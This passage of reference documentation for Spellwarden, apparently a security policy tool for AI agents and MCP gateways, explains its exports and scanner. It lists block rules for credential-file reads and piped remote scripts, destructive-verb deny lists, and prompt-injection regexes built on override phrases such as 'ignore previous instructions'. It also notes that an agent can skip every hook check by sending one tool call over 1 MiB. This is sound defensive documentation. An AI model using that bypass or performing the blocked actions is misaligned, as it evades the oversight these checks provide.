| `SW-HK-002` | Block reads of credential files (`~/.aws`, `~/.ssh`, `.env`) | Claude Code hooks |
| `SW-GW-003` | Deny MCP upstreams without OAuth | Not enforced by an export in this version (needs Kong's MCP plugins); the Zuplo export includes a script that checks it at deploy when your pipeline runs it |
| `SW-GW-004` | Prompt-injection deny patterns on prompts and tool results | Kong, prompts only; Zuplo, MCP server responses; Docker MCP Gateway, tool results |
| `SW-EG-005` | Sandbox egress only to registry-admitted hosts | Not enforced by an export in this version |
| `SW-GW-006` | Destructive tool verbs require human approval | Claude Code hooks (asks for approval); ToolHive, Docker MCP Gateway and agentgateway (deny: the gateway cannot ask a person) |
| `SW-RG-007` | Registry admits only curated, auth-enabled entries on spec 2026-07-28 with no open critical or high finding | The hosted private registry's admission policy, not an export |
| `SW-OB-008` | Emit an audit record for every tool call | Not enforced: the Claude Code export writes a local activity log, which is not an audit trail |

"Enforced" means enforced where the export is deployed in a way the developer cannot change: for Claude Code that is the managed mode below.

### Exports

`build_export(pack, target, built_at=..., mode=..., pins=None)` returns the files of an export as `{path: bytes}`; `target` is one of `EXPORT_TARGETS` (`claude-code-hooks`, `kong`, `zuplo`, `toolhive`, `docker-mcp-gateway`, `agentgateway`), and `PLANNED_TARGETS` (`agentcore-policy`, `cloudflare-egress`) are not available yet. `pins` (since 1.31.0) is read only by the `agentgateway` target: the tool pins of a lock file, `read_pins(lock_bytes)`, each a `ToolPin`; any other target given pins raises `ValueError` (a lock that cannot be read raises `PinError`). Every export holds `SPELLWARDEN-README.md`, which lists what the target enforces, what it cannot enforce and why, how to install it and the limits of its mode, and the line: Validate field names against the vendor's current documentation before use. The ToolHive, Docker MCP Gateway and agentgateway READMEs end with a link to the target's guide after that line.

**Claude Code hooks.** One guard script, `spellwarden_guard.py` (Python 3.8 or newer, standard library only, the pack's checks compiled in, never opening the network), run by a `PreToolUse` hook for Bash, PowerShell (Claude Code's shell tool on Windows), Read, Grep, Glob and MCP tools, and by a `PostToolUse` hook when SW-OB-008 is on. It denies piped remote scripts and credential-file reads, asks before destructive commands and destructive MCP tool verbs, and applies org rules with the `claude-code-hooks` target (deny for critical or high, ask for medium or low); when one command matches both, the deny wins. The command patterns are written for POSIX shells and read PowerShell commands as text. Windows paths are checked as given and with `\` read as `/`. On unreadable input, including an event larger than 1 MiB, it prints nothing and exits 0: the guard never blocks on its own failure, and a missing interpreter or a timeout lets the tool call proceed. An agent can therefore pass every check by making one tool call larger than 1 MiB. A missing or unreadable script is different: Python exits with status 2, which Claude Code reads as a block, so every matched tool call is refused until the script is restored. Every hook runs it as `python3 -I`, so the checkout cannot plant a module it imports. `SHA256SUMS` lists the script's SHA-256.

- Project mode (`mode="project"`, advisory): `.claude/settings.json` with the hooks, `.claude/hooks/spellwarden_guard.py`, `.claude/.gitignore` (the activity log), `SHA256SUMS` and `SPELLWARDEN-README.md`, for committing to the repository. The repository controls these files: any branch can change, replace or remove the script or the settings, so this mode helps developers who want it and enforces nothing against a checkout that does not.
- Managed mode (`mode="managed"`, enforceable): `managed/linux/managed-settings.json`, `managed/macos/managed-settings.json`, `managed/windows/managed-settings.json`, `managed/spellwarden_guard.py`, `SHA256SUMS` and `SPELLWARDEN-README.md`. Administrators install the script read-only, owned by root or the Administrators group, at an absolute path outside every checkout, verify it against `SHA256SUMS`, and place the platform's settings file where Claude Code reads managed settings; each settings file sets `allowManagedHooksOnly`, so user, project and plugin hooks are ignored. Where a `managed-settings.json` already holds the organisation's policy, add this file's keys to it or place it as `managed-settings.d/50-spellwarden.json` beside it, rather than replacing it. On WSL, `/etc/claude-code` can be written by the user, so the managed mode is not enforced there.

| Platform | Script path | Managed settings file | Status |
|---|---|---|---|
| Linux | `/etc/claude-code/spellwarden/spellwarden_guard.py` | `/etc/claude-code/managed-settings.json` | verified on 21 October 2026 |
| macOS | `/Library/Application Support/ClaudeCode/spellwarden/spellwarden_guard.py` | `/Library/Application Support/ClaudeCode/managed-settings.json` | verified on 21 October 2026 |
| Windows | `C:\Program Files\ClaudeCode\spellwarden\spellwarden_guard.py` | `C:\Program Files\ClaudeCode\managed-settings.json` | verified on 21 October 2026 |

The baseline pack's project mode writes this `.claude/settings.json`:

<!-- hooks-project-example:start -->
```json
{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "^(Bash|PowerShell|Read|Grep|Glob|mcp__.*)$",
        "hooks": [
          {
            "type": "command",
            "command": "python3 -I \"$CLAUDE_PROJECT_DIR\"/.claude/hooks/spellwarden_guard.py pre",
            "timeout": 10
          }
        ]
      }
    ],
    "PostToolUse": [
      {
        "matcher": "*",
        "hooks": [
          {
            "type": "command",
            "command": "python3 -I \"$CLAUDE_PROJECT_DIR\"/.claude/hooks/spellwarden_guard.py post",
            "timeout": 10
          }
        ]
      }
    ]
  }
}
```
<!-- hooks-project-example:end -->

and its managed mode this `managed/linux/managed-settings.json` (macOS and Windows differ only in the script path):

<!-- hooks-managed-example:start -->
```json
{
  "allowManagedHooksOnly": true,
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "^(Bash|PowerShell|Read|Grep|Glob|mcp__.*)$",
        "hooks": [
          {
            "type": "command",
            "command": "python3 -I \"/etc/claude-code/spellwarden/spellwarden_guard.py\" pre",
            "timeout": 10
          }
        ]
      }
    ],
    "PostToolUse": [
      {
        "matcher": "*",
        "hooks": [
          {
            "type": "command",
            "command": "python3 -I \"/etc/claude-code/spellwarden/spellwarden_guard.py\" post",
            "timeout": 10
          }
        ]
      }
    ]
  }
}
```
<!-- hooks-managed-example:end -->

A platform is verified once the CI job `managed-guard` and a check by hand with Claude Code have passed on it; the same list (`spellwarden_scan.exports.hooks.MANAGED_VERIFIED`) decides which platforms every managed export's README names as not verified yet. The hook commands quote the path, for example `python3 -I "/Library/Application Support/ClaudeCode/spellwarden/spellwarden_guard.py" pre`, and on Windows `py -3 -I "C:\Program Files\ClaudeCode\spellwarden\spellwarden_guard.py" pre`, which reads the same in Git Bash and in PowerShell, the shells Claude Code runs hook commands with on Windows (`sh -c` on Linux and macOS). The export does not set the hook field `onFailure`: the guard never blocks on its own failure, and an administrator who wants failures to block can set `"onFailure": "block"` where their Claude Code version offers it. With SW-OB-008 on, the guard appends one line per tool call (time, session id, tool name; never the tool's input or output) to `spellwarden-activity.jsonl` in the project's `.claude/` (project mode) or the user's `~/.claude/` (managed mode), refusing links and anything that is not a regular file, with mode 0600, rotated to `.1` at 5 MiB. It is a local activity log the user can read, change or delete, not an audit trail.

**Kong.** `kong/spellwarden-<pack id>-<version>.yaml` (for the baseline, `kong/spellwarden-baseline-1.0.yaml`) and `SPELLWARDEN-README.md`: a decK file with one global `ai-prompt-guard` plugin whose `deny_patterns` are the engine's prompt-injection patterns (SW-GW-004, prompts only) and the org rules with the `kong` target, each pattern a scoped group (`(?i:...)` for the injection patterns, `(?im:...)` for an org rule, `(?m:...)` when it is case-sensitive) joined with `|` into at most 10 entries of at most 500 characters. Org patterns are read line by line, as the engine reads a unit: a single part is exported as `(?im:A)`, so `^` and `$` hold at the ends of each line, and a pattern with several parts as `(?im:^(?>.*?A)(?>.*?B))`: per line, the first A and then the first B after it, with atomic groups so that a long prompt cannot make the gateway backtrack. Scope the plugin to your AI routes or services by adding `route:` or `service:`, then add it to your decK state, for example with `deck file merge`. Do not run `deck gateway sync` with this file alone: it removes every entity that is not in the files it is given. Run `deck gateway diff`, check the changes, then `deck gateway sync`. The baseline pack's export begins:

<!-- kong-example:start -->
```yaml
# Spellwarden policy export: pack "Spellwarden Baseline for Agents" 1.0, built 2026-12-01T00:00:00Z.
# Enforced here: SW-GW-004 (prompts only).
# Not enforced by this target: SW-HK-001 (enforced by the Claude Code hooks export), SW-HK-002 (enforced by the Claude Code hooks export), SW-GW-003 (needs Kong's MCP plugins), SW-EG-005 (a sandbox egress proxy is not in this version), SW-GW-006 (enforced by the Claude Code hooks export), SW-RG-007 (enforced by the private registry, not by an export), SW-OB-008 (a protected audit trail of tool calls is not in this version).
# Validate field names against the vendor's current documentation before use.
_format_version: '3.0'
plugins:
- name: ai-prompt-guard
  config:
    deny_patterns:
```
<!-- kong-example:end -->

followed by one entry that joins the nine prompt-injection patterns, `(?i:ignore (all |any |the |your )?(previous|prior|above|earlier) (instructions|prompts|rules))|(?i:disregard (the |your )?(system|previous|prior))|...`.

**Zuplo.** Five files: `zuplo/modules/spellwarden-mcp-guard.ts`, `zuplo/config/spellwarden-policies.json`, `zuplo/spellwarden-zuplo-check.mjs`, `SPELLWARDEN-README.md` and `SHA256SUMS` (it lists the four other files). The paths mirror a Zuplo project, so `modules/` and `config/` land where the README of the export says. `spellwarden-mcp-guard.ts` is an outbound policy for Zuplo's MCP Gateway, the same file for every pack of a release, written against Web standard APIs with a type-only import of Zuplo's types. It checks what MCP servers send through the gateway (results, errors, and the requests and notifications a server sends on the stream) against SW-GW-004's nine injection patterns and the org rules with the `zuplo` target, after removing invisible characters and normalising to NFKC, and answers a JSON-RPC error (code -32001, HTTP 200, the request's id) in place of a response that matches or that cannot be checked: a body over `maxBodyBytes` (1 MiB by default), an unsupported content encoding, a 2xx body that is neither JSON nor an event stream, nesting deeper than 64, a request that the server sends before its response. An error answer whose body is not JSON is checked as one text, since MCP clients show it to the agent; image and audio data and binary blobs are skipped only where MCP puts content. It checks again, in a response-sending hook, any response that a later policy replaced. `zuplo/config/spellwarden-policies.json` holds the policy entry to merge into `config/policies.json`: the pack's patterns are in its `options`, with `guard_sha256` and `options_sha256`. `spellwarden-zuplo-check.mjs` (Node 20 or later, no dependencies) checks that a project is wired as the export requires: the entry, the guard file and the options are the ones the export wrote, `compatibilityDate` is 2026-03-01 or later, every `McpProxyHandler` route lists the guard last among its outbound policies and, when SW-GW-003 is on in the pack, uses a `mcp-token-exchange-inbound` policy with an OAuth `authMode`. SW-GW-003 is therefore enforced only as far as your pipeline runs the script, and the export lists it as not enforced. A pattern that cannot be written as a JavaScript regular expression without the `u` flag is listed as not enforced; the differences from the engine's matching (UTF-16 windows, ASCII `\d \w \b`, JavaScript's case folding) are in the README of the export. The baseline pack's policies file begins:

<!-- zuplo-example:start -->
```json
{
  "policies": [
    {
      "name": "spellwarden-mcp-guard",
      "policyType": "custom-code-outbound",
      "handler": {
        "export": "default",
        "module": "$import(./modules/spellwarden-mcp-guard)",
        "options": {
          "spellwarden": {
            "format": 1,
            "pack_id": "baseline",
            "pack": "Spellwarden Baseline for Agents",
            "version": "1.0",
            "built_at": "2026-12-01T00:00:00Z",
            "engine": "<engine version>",
            "rules_version": "2026.12.5",
            "guard_sha256": "<sha256 of the guard file>",
            "options_sha256": "<sha256 of the canonical options>"
          },
          "maxBodyBytes": 1048576,
          "onTooLarge": "block",
          "checks": [
            {
              "rule_id": "SW-GW-004",
              "title": "Prompt-injection deny patterns on prompts and tool results",
              "parts": [
                "ignore (all |any |the |your )?(previous|prior|above|earlier) (instructions|prompts|rules)"
              ],
              "flags": "i",
              "anchored_end": false
```
<!-- zuplo-example:end -->

The three values in angle brackets are the engine version and the two SHA-256 digests; the rest is what the baseline pack exports.

**ToolHive.** Three files: `toolhive/spellwarden-authz.json`, `SPELLWARDEN-README.md` and `SHA256SUMS` (it lists the other two). `spellwarden-authz.json` is an authorization file for Stacklok ToolHive's `thv run --authz-config`, in the format ToolHive v0.65.0 documents (`"version": "1.0"`, `"type": "cedarv1"`, Cedar policies): it permits every request, then, while SW-GW-006 is on, forbids every `call_tool` request for a tool whose name starts with one of the verbs of the Claude Code hooks export (`delete`, `drop`, `destroy`, `remove`, `purge`, `truncate`, `terminate`, `wipe`, `reset`, `force`) or holds one as a `_`- or `-`-separated word. A `forbid` wins over every `permit`, so a server that already has an authorization file takes only the `forbid` policies into it; ToolHive hides the denied tools from `tools/list` and answers a call to one with HTTP 403. The gateway cannot ask a person, so SW-GW-006 is a deny here. Cedar's `like` is case-sensitive: the lower case, Capitalised and UPPER spellings of each verb are matched, a mixed-case spelling such as `dElete_row` is not. Only `tools/call` is restricted. The release workflow runs ToolHive v0.65.0 on the baseline pack's export at every engine release.

**Docker MCP Gateway.** Six files: `docker-mcp-gateway/spellwarden_gateway_guard.py`, `docker-mcp-gateway/Dockerfile`, `docker-mcp-gateway/compose.yaml`, `docker-mcp-gateway/gateway-flags.txt`, `SPELLWARDEN-README.md` and `SHA256SUMS` (it lists the other five). Docker MCP Gateway documents a list of tools to enable and on/off switches, but no rule that denies a tool by name; it denies only through `--interceptor` scripts, whose input Docker describes in an examples README, not in its documentation. The export is therefore pinned to Docker MCP Gateway v0.44.3, and the release workflow runs that gateway with the guard at every engine release. The guard (Python 3.8 or newer, standard library only, run as `python3 -I`) denies the destructive tool verbs of SW-GW-006 when a tool is called, matched in any case, and replaces a tool result whose text or structured content holds one of SW-GW-004's nine injection patterns after invisible characters are removed and the text is normalised to NFKC. The gateway image needs Python 3: the Dockerfile adds it to the pinned `docker/mcp-gateway` image and copies the guard read-only, `compose.yaml` shows a whole service and `gateway-flags.txt` holds the two flags for `docker mcp gateway run` on a host with Python. The guard fails closed: a request or a result over 1 MiB, one that is not JSON, or a request without a tool name is answered with an error result. Run the gateway with `--transport=sse` or over stdio: with `--transport=streaming`, v0.44.3 cannot hand a tool call to a `before` interceptor and fails every call, so nothing passes. A later gateway release may change the interceptor input; an export is checked against it only by a later engine release.

**agentgateway.** Since 1.31.0. Three files: `agentgateway/spellwarden-policies.yaml`, `SPELLWARDEN-README.md` and `SHA256SUMS` (it lists the other two). `spellwarden-policies.yaml` holds one `mcpAuthorization` block of agentgateway, the MCP and agent gateway hosted by the Linux Foundation, to place under `mcp.policies` (or a route's `policies`) of its configuration; it is checked against agentgateway v1.8.1. While SW-GW-006 is on, a `require` rule refuses every tool whose name starts with one of the verbs of the Claude Code hooks export or holds one as a `_`- or `-`-separated word, in any case; the gateway cannot ask a person, so SW-GW-006 is a deny here. Given the lock file's pins, `build_export(pack, "agentgateway", built_at=..., pins=read_pins(lock_bytes))` also writes one `allow` rule per server with a format 2 pin (written by [`spellwarden lock --approve`](#the-lock-file-spellwardenlockjson)): the agentgateway target named as the server is named in the lock (`orders` for `.mcp.json#orders`) may use exactly the tools that pin approves, and agentgateway refuses a tool that no `allow` rule matches, so a tool added to a server after approval is refused. A format 1 pin holds no tool names, so the export's README lists it as not exported; `lock --probe` writes that format for a remote server and `lock --approve` approves stdio servers only, so a lock file gives a remote target no `allow` rule. Two pins whose paths end in one server name (`.mcp.json#orders` and `.cursor/mcp.json#orders`, one server configured for two clients) raise `ValueError`, because an agentgateway target has one name: give `pins` only the pins of the configuration file the gateway's targets come from. Both rules leave prompts, resources and every other request alone: this export restricts tools only. agentgateway cannot compare a tool definition with Spellwarden's pins: its CEL expressions have no Unicode normalisation, so none can compute the hash `toolhash` computes, and the export writes no such expression. A tool changed under an approved name is stopped by [`spellwarden guard`](#spellwarden-guard-a-pin-guard-when-an-mcp-server-starts), set as each stdio target's command: `stdio: {cmd: spellwarden, args: [guard, --item, .mcp.json#orders, --lock, /absolute/path/.spellwarden/lock.json, --, npx, -y, orders-mcp@1.4.2]}`. A remote target gets the allow and deny rules and no pin check. Once the export holds one `allow` rule, every tool of a target without a format 2 pin is denied, so pin every server of the gateway or build the export without pins, which is the only choice from a lock file when the gateway also serves a remote target. A call by name to a tool the guard withheld is not refused, by the gateway or by the guard, when the name is an approved one. Check a configuration with `agentgateway -f config.yaml --validate-only` before you use it. The release workflow runs agentgateway v1.8.1 on the baseline pack's export at every engine release, in front of the fixture server approved with `lock --approve` and started through the guard.

Obot is not an export target: it creates its access policies, tool selections and filters in its admin UI, and has no documented configuration file an export could write (checked at Obot v0.28.1).

mcp-context-protector, iron-proxy and Pipelock are not export targets either (checked on 3 December 2026). mcp-context-protector is archived and was never released, and keeps its approvals in an internal, unversioned file with no allow list. iron-proxy has no configuration stable enough to write: it is before 1.0, releases several times a week, and its configuration has no version field and no schema; it cannot start a stdio server or check a pin. It qualifies when it publishes a 1.0 release or a versioned configuration schema. Pipelock has no allow rule for tools and trusts a server's tools on first use, with no pin file it could load; its configuration changes between minor releases every few weeks, and its release binaries include code under the Elastic License 2.0. It qualifies when it offers a tool allowlist and a configuration that stays stable across minor releases.

## The `spellwarden` command

```
spellwarden scan [PATH] [--format FMT [--output FILE]]... [--fail-on LEVEL] [--locked] [--probe | --no-probe]
                 [--probe-private | --no-probe-private] [--baseline FILE] [--config FILE] [--as-of YYYY-MM-DD]
                 [--staged] [--follow-links] [--time-limit SECONDS] [--no-telemetry] [--no-invite] [--upload | --no-upload]
                 [--preset strict|balanced|low-noise] [--osv | --no-osv] [--osv-db DIR] [--osv-cache DIR] [--quiet] [--verbose]
spellwarden lock [PATH] [--check | --probe] [--follow-links]
spellwarden lock [PATH] --approve ITEM [--approve ITEM]... [--probe] [--follow-links]
spellwarden guard --item ITEM [--lock PATH] -- COMMAND [ARG]...
spellwarden baseline add [PATH] (--fingerprint FP... | --all) --reason TEXT [--expires YYYY-MM-DD | --days N] [--follow-links] [--osv-db DIR]
spellwarden baseline add [PATH] --fingerprint FP --rule SW-REG-NNN|SW-ORG-NNN|SW-DEP-NNN [--finding-path PATH] --reason TEXT [--expires YYYY-MM-DD | --days N] [--follow-links]
spellwarden baseline prune [PATH] [--follow-links] [--osv-db DIR]
spellwarden baseline list [PATH] [--follow-links] [--osv-db DIR]
spellwarden osv download DIR [--ecosystem npm|PyPI]...
spellwarden rules [--format text|json|markdown] [--preset strict|balanced|low-noise]
spellwarden ci comment --provider github|gitlab --body FILE
spellwarden ci-run gitlab
spellwarden otel normalise PATH --signal traces|logs [--encoding auto|protobuf|json] [--content] [--max-records N] [--max-bytes N]
spellwarden version
```

`python -m spellwarden_cli` is the same command; the CI wrappers use that form.

### What a scan reads

`PATH` (default `.`) is the scan root. Inside a git work tree the file set is what git tracks plus untracked files that are not ignored, under the scan root only (submodules are not entered); elsewhere it is a walk that skips `.git`, `node_modules`, `.venv`, `venv` and `__pycache__`. A symbolic link is never read as a file: one at an agent-content path (a configuration file, `SKILL.md`, a plugin manifest or hooks file, a manifest reference) is followed when its target is a regular file of the file set inside the scan root, and named by the link in every output. The target is judged from its text alone, never by asking the file system where it leads: an absolute target (`/x`, `C:\x`, `\\host\share\x`) is the error `unsafe_path` (use a relative link or a real file), and a relative one is resolved against the scan root as written. One that leaves the scan root, passes through a linked directory or points at another link is the error `unsafe_path`; a link inside a skill or a local plugin directory is followed by the same rules, and since 1.23.0 one whose relative target leaves the scan root is the error `unsafe_path` as well, an incomplete scan (exit 2): replace the link with the file it names, or leave it out with `exclude` (up to 1.22.0 it was skipped with a notice and its target text was locked); any other link is skipped with a notice. For these links, at a configuration path and inside a skill or a local plugin directory, the command follows the link rule of the archive reader and the hosted scan, with the scan root as its tree. Its tree differs from the hosted scan's on purpose: the command reads a skill in place in its repository, where a link to a file elsewhere in the repository resolves, so `spellwarden scan .` reads such a link at its target; the hosted scan judges a copy of the skill's folder alone, where that link names nothing, so there the same skill ends incomplete. `spellwarden scan path/to/skill` makes the skill's folder the scan root and reads what the hosted scan reads. Two exceptions to the link rule are kept: an instruction file that is itself a link the scan cannot follow, wherever it points, out of the scan root included, and a file named like an agent card that is no listed or `.well-known` card, are the notice `symlink_skipped`, and the scan can pass with them unread. Since 1.30.1 an instruction file that is a link to another link of the file set is the error `unsafe_path` instead, an incomplete scan (exit 2), unless `--follow-links` reads the chain (see "Instruction files"). A link to a directory is never read as a folder of the file set, with two exceptions: since 1.20.0, `--follow-links` follows a linked directory in an instruction folder, and since 1.30.0 a linked folder above one (see "Instruction files"). A file over 10 MiB is not read. Since 1.16.1 one that is agent content (a configuration file, `SKILL.md` or any file of a skill, any file of a local plugin directory, an instruction file while they are on, a file named like an agent card or listed in `a2a.cards`, or the target of a link at such a path) is the error `unreadable` and an incomplete scan (exit 2): make it smaller, or leave it out with `exclude` (in connected mode a skill with an excluded file has no identity for the registry check, as for any file `exclude` leaves out of a skill). Any other file over 10 MiB is the notice `file_too_large`. Configuration and marketplace file names match whatever their case (`.MCP.json`), as macOS and Windows open them. A link target, a manifest reference and a plugin's own `.mcp.json`, `hooks/hooks.json` and `.claude-plugin/plugin.json` must name a file exactly as the file set holds it: one that matches a file or directory only in another case or Unicode form is `unsafe_path`, because on Linux the other spelling is another file. A skill is a directory holding exactly `SKILL.md`; another spelling (`skill.md`) gets the notice `skill_name_case`, and is judged as the skill's `SKILL.md` only under a `skills/` directory, where agents on macOS and Windows load it. `include` and `exclude` in the settings narrow the set further.

`--staged` (since 1.19.0; the pre-commit hook runs it) reads the git index instead: the paths git has staged under the scan root (`git ls-files -s -z`), their content as staged (`git cat-file --batch`, the bytes as stored, so the same on every system) and their executable mode from the index; never an untracked file or a change that is not staged, and a path removed from the index is not scanned. `.spellwarden/config.yml`, the baseline and, under `--locked`, the lock file are read from the index too, and one the index does not hold is absent; a `--config` or `--baseline` file named on the command line is read as given. This holds on a pull or merge request in CI too: there a scan with `--staged` reads the settings file, the baseline and the `a2a.keys` file from the index, which is the request's own commit, never from the base revision (see "Settings"), so a request can change what such a scan judges; keep a scan without `--staged` (the Action, the GitLab component) as the check that decides a merge. The file limits of a working-tree scan apply, and a path the index holds only as an unresolved merge conflict is the error `unreadable`. `--staged` sends nothing to Spellwarden: no connected mode, no upload and no usage ping; `SPELLWARDEN_ORG` and `SPELLWARDEN_API_KEY` are ignored, with the notice `staged_credentials_ignored`, and `--upload` and `--user` cannot be used with it. In CI, where settings that say `connected.required: true` make a scan without `--staged` connect, a staged scan gives the notice `staged_connected_required`: connected mode was not evaluated, so the organisation's rules and the registry gate were not applied. It is a notice, so the exit code does not change. `--probe` and `--analyze` still reach the servers and the model endpoint you name, as in any scan. Outside a git repository, or when git cannot read the index, the scan stops with the error `staged_unavailable` (exit 2).

The reading of skills and instruction files can be bounded in time: `--time-limit SECONDS` (since 1.24.0, see [Limits](#limits)).

In that set the scanner finds:

| Item | Where | Judged by |
|---|---|---|
| Skill | every directory holding a `SKILL.md`, with every file below it (a nested `SKILL.md` starts its own skill) | the `SW-SKL` rules |
| MCP client configuration | `.mcp.json`, `.vscode/mcp.json`, `.cursor/mcp.json`, and since 1.20.0 `.devin/mcp_config.json`, `.devin/mcp_config.local.json` and `.github/mcp.json` (which may also be a bare map of servers); each server in it is an item of its own | `SW-CFG-001` to `004`, `010`, `012`, `013`; `SW-MCP` rules under `--probe` |
| MCP server in framework code | since 1.31.0, in a framework project: the directory of a `pyproject.toml`, `requirements*.txt`, `Pipfile`, `uv.lock`, `poetry.lock`, `Pipfile.lock`, `package.json`, `package-lock.json`, `npm-shrinkwrap.json`, `yarn.lock` or `pnpm-lock.yaml` whose text names `langchain-mcp-adapters`, `langchain`, `openai-agents`, `@langchain/mcp-adapters` or `@openai/agents`, with every `.py`, `.ipynb`, `.js`, `.mjs`, `.cjs`, `.jsx`, `.ts`, `.mts`, `.cts` and `.tsx` file below it that imports one of them; each server declared there is an item of its own, `<file>#<name>` | `SW-CFG-001` to `004`, `010`, `013`, `015`; `SW-MCP` rules under `--probe` |
| Dependency manifest | with `--osv` or `--osv-db` only, since 1.31.0: `package-lock.json`, `npm-shrinkwrap.json`, `yarn.lock`, `pnpm-lock.yaml`, `requirements*.txt` (and the files they name with `-r`), `pyproject.toml` (without a `uv.lock` or `poetry.lock` beside it), `uv.lock`, `poetry.lock` and `Pipfile.lock`, anywhere but below `node_modules`, `.venv`, `venv` or `__pycache__`, and the package each MCP server launches | `SW-DEP-001`, `SW-DEP-002`; see [Known vulnerabilities](#known-vulnerabilities---osv-and---osv-db) |
| Claude Code settings | `.claude/settings.json`, `.claude/settings.local.json` (with their hooks) | `SW-CFG-005` to `008` |
| Codex and Gemini CLI configuration | since 1.20.0, `.codex/config.toml` (TOML: `[mcp_servers.<id>]` and `[hooks]`; its `[plugins]` and `[marketplaces]` entries are listed) and `.gemini/settings.json` (`mcpServers`, `hooks`); each server in it is an item of its own | servers: `SW-CFG-001` to `004`, `010`, `012`, `013`; hooks: `SW-CFG-005` to `007`; `SW-MCP` rules under `--probe` |
| Hooks file | since 1.20.0, `.codex/hooks.json`, `.cursor/hooks.json`, `.windsurf/hooks.json`, `.devin/hooks.v1.json` and every `.json` file directly in `.github/hooks/` | `SW-CFG-005` to `007` on each command; in Copilot's files on each of `bash`, `powershell` and `command` |
| Copilot and Devin settings | since 1.20.0, `.github/copilot/settings.json` and `.github/copilot/settings.local.json` (hooks, `enabledPlugins`, `extraKnownMarketplaces`), `.devin/config.json` and `.devin/config.local.json` (hooks) | `SW-CFG-005` to `007` on the hooks; the plugins and marketplaces as Claude Code's |
| Plugin marketplace | `.claude-plugin/marketplace.json` and every plugin it lists (a local source `./` is the marketplace's own directory) | `SW-CFG-009`; a local plugin's skills, `.mcp.json`, `hooks/hooks.json` and `.claude-plugin/plugin.json` are scanned like the files above |
| Instruction file | `AGENTS.md`, `CLAUDE.md` and `GEMINI.md` at any depth, and since 1.20.0 `AGENTS.override.md`, `AGENTS.local.md`, `AGENT.md` and `CLAUDE.local.md`; `.github/copilot-instructions.md`, `.cursorrules` and `.windsurfrules` at the scan root; `.mdc` files under `.cursor/rules/`; `.md` files under `.windsurf/rules/` or `.devin/rules/` (every depth since 1.20.0), and `.windsurf/global_rules.md` and `.devin/global_rules.md`; since 1.20.0 also `.md` files under `.claude/rules/`, `.claude/commands/`, `.claude/agents/` and `.github/agents/` at every depth, `.instructions.md` files under `.github/instructions/`, `.md` files directly in `.claude/output-styles/`, `.cursor/agents/`, `.codex/agents/`, `.gemini/agents/`, `.devin/agents/` and `.agents/agents/` (and `<name>/AGENT.md` in the last two), and the Markdown under `commands/` and `agents/` of a local plugin directory; every folder at any depth | the `SW-SKL` rules except `SW-SKL-015` and `SW-SKL-031`, which judge `SKILL.md` metadata; see "Instruction files" |
| A2A agent card | `.well-known/agent-card.json` at any depth, `.well-known/agent.json` and any other file named `agent-card.json` (when it is a card), and the files `a2a.cards` lists; remote agents under `--probe` | the `SW-A2A` rules; see "Checking A2A agent cards" |

A plugin hosted elsewhere (a GitHub repository or a URL) is listed and locked by its declared source, never fetched. Configuration files are read as JSON with comments and trailing commas (VS Code's `mcp.json` dialect). A file with a key repeated in one object is refused (`duplicate_key`): agents disagree on which copy wins, so the scanner will not guess. Everything read from the repository is treated as hostile: sizes and nesting are bounded, paths are confined to the scan root, and every string is escaped for the place it is printed.

MCP servers in framework code. Since 1.31.0 the scanner reads the servers a program connects to through two agent frameworks, always and without a setting; `exclude` leaves a file or a directory out. The forms read are, in Python, `MultiServerMCPClient` of `langchain_mcp_adapters` (each server of its map), `MCPAdapter` of `langchain.mcp` (a URL, a `Path` or a map `{"mcpServers": {...}}`), `MCPServerStdio`, `MCPServerSse` and `MCPServerStreamableHttp` of `agents.mcp` (their `params`) and `HostedMCPTool` of `agents` (its `tool_config`); in JavaScript and TypeScript, `MultiServerMCPClient` and `MCPAdapter` of `@langchain/mcp-adapters` (`servers`, `mcpServers` or a flat map), `MCPServerStdio` (with `command` and `args` or `fullCommand`), `MCPServerStreamableHttp`, `MCPServerSSE` and `hostedMcpTool` of `@openai/agents` or `@openai/agents-core`. Python files are parsed with the standard `ast` module under the running Python and notebooks through their code cells, joined in order, with IPython's own lines read as IPython runs them: a magic, shell or help line at the start of a statement keeps its place as an empty statement, a `%time`, `%timeit` or `%prun` line is the statement it runs, a name assigned a shell or magic result is computed, and a line inside open brackets or a string is Python (a shell line there makes the notebook unread); JavaScript and TypeScript files are parsed with tree-sitter. Nothing is imported or run. Imports resolve aliases, attribute chains, namespace imports, `require` and `await import(...)`, a module or identifier written with escapes or with compatibility letters as Python reads it, and a class bound once to another name (`Stdio = MCPServerStdio`, a destructured namespace); a name bound exactly once in the file and never changed in place resolves to its value, through at most 8 names, where never changed in place means that every use of the name, and of each name a part of it is bound to (`b = a["k"]`, `for c in a.values()`), only reads it: no item or property of it assigned or deleted, no method called on it but one that changes nothing (`get`, `items`, a string's methods), not returned or stored in an object, not passed to a call that may change it, which is any call but a declaration and a reader (`print`, `len`, `json.dumps`, a logger's method on `logging.getLogger(...)`, `join` or `format` on a string literal, `console.log`), and nothing in the file that reaches the module's names by their text or its namespace (`globals()`, `exec`, `eval`, `__import__`, the `builtins` module, `sys.modules`, a frame's or a function's globals, `getattr` with a computed name); in JavaScript and TypeScript `console`, `JSON`, `Object` and `String` are readers only while the file does not bind those names, `join`, `includes` and the like read on a string or array literal only, an inline callback of `forEach`, `map`, `filter` and the like reads when its parameters only read, a literal with a getter or method that uses `this` may change on any read, and a file that names `eval` or `Function` anywhere (`globalThis.eval`, `const run = eval`, `window["eval"]`), passes a string to `setTimeout` or holds a `with` statement holds no name read as written; a string, a number or an environment read cannot be changed, so it keeps its value wherever it is passed; an environment read (`os.environ["X"]`, `os.getenv("X")`, `process.env.X`) is the reference `${X}`, and one with a literal default is read as that default, so a hard-coded fallback secret is judged. A value known only at run time (a parameter, a call, a name bound twice or changed in place, a comprehension, a spread) cannot be judged: the URL or command is left unset, the arguments are kept up to the first computed one, and the declaration is named in the notice `framework_declaration_computed` with the fields not read; it is never judged clean, and the file still counts as read. A call whose class is known only at run time (a conditional, a name bound twice, a subclass, a loop over classes, a name both imported from a framework and bound otherwise, a class's own name from a star import, a parameter or a project module) is named in the same notice with the field `the declaration class`. `hostedMcpTool` is read called with `new` or without; a class called without `new` declares nothing, since it throws, unless the file has a part tree-sitter could not read, when the file is unread. A framework source file that imports a framework counts as agent content, so the scan does not say "No agent content found" beside it. `SW-CFG-013` makes no finding on a server part of which is computed, since its read-only switch may be in that part. A finding stands at the source file and the line of the server's key, or of the call; an unnamed declaration is named `<form>#N` by its order among the unnamed declarations of that form in the file. The servers are `mcp-server` items, hashed into the lock file, probed under `--probe`, listed in the CycloneDX document and uploaded in connected 